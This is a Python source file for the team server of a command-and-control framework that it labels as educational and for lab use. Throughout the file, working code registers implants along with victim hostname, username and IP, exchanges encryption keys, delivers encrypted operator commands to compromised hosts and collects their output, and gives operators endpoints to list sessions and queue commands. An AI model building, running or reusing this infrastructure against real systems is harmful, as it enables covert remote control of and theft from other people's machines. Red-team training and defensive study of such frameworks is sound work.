"""
Team Server — the central C2 backend.

FastAPI is chosen over Flask because:
- Built-in async support (handles multiple concurrent implant check-ins)
- Automatic request validation via Pydantic models
- Built-in OpenAPI documentation (useful for operator tooling)
- Better performance under concurrent load
"""

import json
import secrets
import base64
from datetime import datetime
from typing import Optional

from fastapi import FastAPI, Depends, HTTPException, Header
from pydantic import BaseModel
from sqlalchemy.orm import Session as DBSession

from server.database import get_db, init_db
from server.models import Session as ImplantSession, Task
from console.crypto import (
    generate_keypair,
    derive_shared_secret,
    encrypt,
    decrypt
)

# ── INITIALISATION ────────────────────────────────────────────────────────────
app = FastAPI(
    title="C2 Team Server",
    description="Educational C2 framework — lab use only",
    docs_url=None,      # Disable public docs in production
    redoc_url=None,
)

# Operator API key — in production, use a proper auth system
# This is checked on all operator-facing endpoints
OPERATOR_API_KEY = secrets.token_hex(32)

@app.on_event("startup")
def startup():
    init_db()
    print(f"\n[+] Team server started")
    print(f"[+] Operator API key: {OPERATOR_API_KEY}")
    print(f"[+] Listening on 0.0.0.0:8443\n")


# ── REQUEST/RESPONSE MODELS ───────────────────────────────────────────────────
class RegistrationRequest(BaseModel):
    """
    Sent by an implant when it first contacts the server.
    Contains the implant's ECDH public key (base64) and metadata.
    """
    session_id:      str
    public_key:      str       # Base64-encoded X25519 public key
    hostname:        str
    username:        str
    os_info:         str
    ip_address:      str


class CheckinRequest(BaseModel):
    """
    Periodic check-in from an implant.
    The payload is AES-256-GCM encrypted — decrypted server-side.
    Contains: {"status": "alive", "sequence": N}
    """
    payload: dict              # {"nonce": "...", "ciphertext": "..."}


class ResultRequest(BaseModel):
    """
    Task result submission from an implant.
    The payload is encrypted and contains: {"task_id": "...", "output": "..."}
    """
    payload: dict


class TaskRequest(BaseModel):
    """Command queued by an operator."""
    command: str


# ── IMPLANT ENDPOINTS ─────────────────────────────────────────────────────────
@app.post("/register")
async def register(
    request: RegistrationRequest,
    db: DBSession = Depends(get_db)
):
    """
    Handle implant registration — performs ECDH key exchange.
    
    Key exchange process:
    1. Receive implant's public key
    2. Generate server ECDH keypair
    3. Derive shared AES key from: server_private + implant_public
    4. Return server's public key (implant derives same key independently)
    5. Store the derived AES key in the database for this session
    
    After this exchange, all communication is AES-256-GCM encrypted.
    The raw AES key never appears in transit — only public keys cross the wire.
    """
    # Check if this session already exists (implant restarted or reconnected)
    existing = db.query(ImplantSession).filter(
        ImplantSession.session_id == request.session_id
    ).first()
    
    if existing:
        # Session reconnecting — update last_seen and reuse existing key
        existing.last_seen = datetime.now()
        existing.active = True
        db.commit()
        
        # Return success — implant already has the key from initial registration
        return {"status": "reconnected", "session_id": request.session_id}
    
    # New session — perform ECDH key exchange
    server_private_key, server_public_key_bytes = generate_keypair()
    
    # Decode the implant's public key from base64
    
    implant_public_key_bytes = base64.b64decode(request.public_key)
    
    # Derive the shared AES-256 key
    # Both server (here) and implant (independently) arrive at the same key
    aes_key = derive_shared_secret(server_private_key, implant_public_key_bytes)
    
    # Store the session in the database
    session = ImplantSession(
        session_id   = request.session_id,
        hostname     = request.hostname,
        username     = request.username,
        os_info      = request.os_info,
        ip_address   = request.ip_address,
        aes_key_hex  = aes_key.hex(),   # Store as hex string
        first_seen   = datetime.now(),
        last_seen    = datetime.now(),
        active       = True,
    )
    db.add(session)
    db.commit()
    
    print(f"[+] New session: {request.session_id} | "
          f"{request.username}@{request.hostname} | {request.ip_address}")
    
    # Return the server's public key — implant uses this to derive the same key
    return {
        "status":     "registered",
        "session_id": request.session_id,
        "public_key": base64.b64encode(server_public_key_bytes).decode()
    }


@app.post("/checkin/{session_id}")
async def checkin(
    session_id: str,
    request: CheckinRequest,
    db: DBSession = Depends(get_db)
):
    """
    Handle an implant check-in.
    
    The implant calls this endpoint on every sleep cycle.
    The server:
    1. Validates the session exists
    2. Updates the last_seen timestamp
    3. Decrypts the check-in payload (verifying AES-GCM integrity)
    4. Finds all PENDING tasks for this session
    5. Marks them as SENT and returns them (encrypted) to the implant
    
    If no tasks are pending, returns an encrypted empty task list.
    The response is always encrypted — even "no tasks" is not visible to
    a network observer.
    """
    # Look up this session
    session = db.query(ImplantSession).filter(
        ImplantSession.session_id == session_id
    ).first()
    
    if not session:
        # Don't reveal whether the session exists or not
        raise HTTPException(status_code=404, detail="Not found")
    
    # Retrieve the AES key for this session
    aes_key = bytes.fromhex(session.aes_key_hex)
    
    # Decrypt and verify the check-in payload
    # InvalidTag exception here means the message was tampered with
    try:
        decrypted = decrypt(request.payload, aes_key)
        checkin_data = json.loads(decrypted)
    except Exception as e:
        raise HTTPException(status_code=400, detail="Decryption failed")
    
    # Update last seen timestamp
    session.last_seen = datetime.now()
    db.commit()
    
    # Find all pending tasks for this session
    pending_tasks = db.query(Task).filter(
        Task.session_id == session_id,
        Task.status == "PENDING"
    ).all()
    
    # Prepare task list for the implant
    tasks_payload = []
    for task in pending_tasks:
        tasks_payload.append({
            "task_id": task.task_id,
            "command": task.command,
        })
        # Mark as SENT — won't be returned again on next check-in
        task.status = "SENT"
    
    db.commit()
    
    # Encrypt the task list with the session's AES key
    response_plaintext = json.dumps({"tasks": tasks_payload})
    encrypted_response = encrypt(response_plaintext, aes_key)
    
    return {"payload": encrypted_response}


@app.post("/result/{session_id}")
async def receive_result(
    session_id: str,
    request: ResultRequest,
    db: DBSession = Depends(get_db)
):
    """
    Receive task execution results from an implant.
    
    The implant sends results encrypted with the session AES key.
    The decrypted payload contains: {"task_id": "...", "output": "..."}
    """
    session = db.query(ImplantSession).filter(
        ImplantSession.session_id == session_id
    ).first()
    
    if not session:
        raise HTTPException(status_code=404, detail="Not found")
    
    aes_key = bytes.fromhex(session.aes_key_hex)
    
    try:
        decrypted = decrypt(request.payload, aes_key)
        result_data = json.loads(decrypted)
    except Exception:
        raise HTTPException(status_code=400, detail="Decryption failed")
    
    # Update the task record with the result
    task = db.query(Task).filter(
        Task.task_id == result_data.get("task_id")
    ).first()
    
    if task:
        task.status       = "DONE"
        task.result       = result_data.get("output", "")
        task.completed_at = datetime.now()
        db.commit()
        
        print(f"[+] Result for task {task.task_id[:8]}... "
              f"from {session_id[:8]}...")
    
    return {"status": "received"}


# ── OPERATOR ENDPOINTS ────────────────────────────────────────────────────────
def verify_operator(x_api_key: str = Header(None)):
    """
    Dependency that verifies the operator's API key.
    All operator-facing endpoints require this header.
    """
    if x_api_key != OPERATOR_API_KEY:
        raise HTTPException(status_code=403, detail="Invalid API key")
    return x_api_key


@app.get("/sessions")
async def list_sessions(
    db: DBSession = Depends(get_db),
    _: str = Depends(verify_operator)
):
    """Return all active sessions for the operator console."""
    sessions = db.query(ImplantSession).filter(
        ImplantSession.active == True
    ).all()
    
    return [{
        "session_id": s.session_id,
        "hostname":   s.hostname,
        "username":   s.username,
        "os_info":    s.os_info,
        "ip_address": s.ip_address,
        "last_seen":  s.last_seen.isoformat() if s.last_seen else None,
        "first_seen": s.first_seen.isoformat() if s.first_seen else None,
    } for s in sessions]


@app.post("/task/{session_id}")
async def queue_task(
    session_id: str,
    request: TaskRequest,
    db: DBSession = Depends(get_db),
    _: str = Depends(verify_operator)
):
    """
    Queue a command for execution by a specific implant.
    The command is stored as plaintext in the database.
    It is encrypted only when delivered to the implant during check-in.
    """
    session = db.query(ImplantSession).filter(
        ImplantSession.session_id == session_id,
        ImplantSession.active == True
    ).first()
    
    if not session:
        raise HTTPException(status_code=404, detail="Session not found")
    
    task = Task(
        session_id = session_id,
        command    = request.command,
        status     = "PENDING",
    )
    db.add(task)
    db.commit()
    
    print(f"[+] Task queued for {session_id[:8]}...: {request.command}")
    return {"task_id": task.task_id, "status": "queued"}


@app.get("/tasks/{session_id}")
async def get_tasks(
    session_id: str,
    db: DBSession = Depends(get_db),
    _: str = Depends(verify_operator)
):
    """Return all tasks for a session — operator views results here."""
    tasks = db.query(Task).filter(
        Task.session_id == session_id
    ).order_by(Task.created_at.desc()).limit(20).all()
    
    return [{
        "task_id":      t.task_id,
        "command":      t.command,
        "status":       t.status,
        "result":       t.result,
        "created_at":   t.created_at.isoformat(),
        "completed_at": t.completed_at.isoformat() if t.completed_at else None,
    } for t in tasks]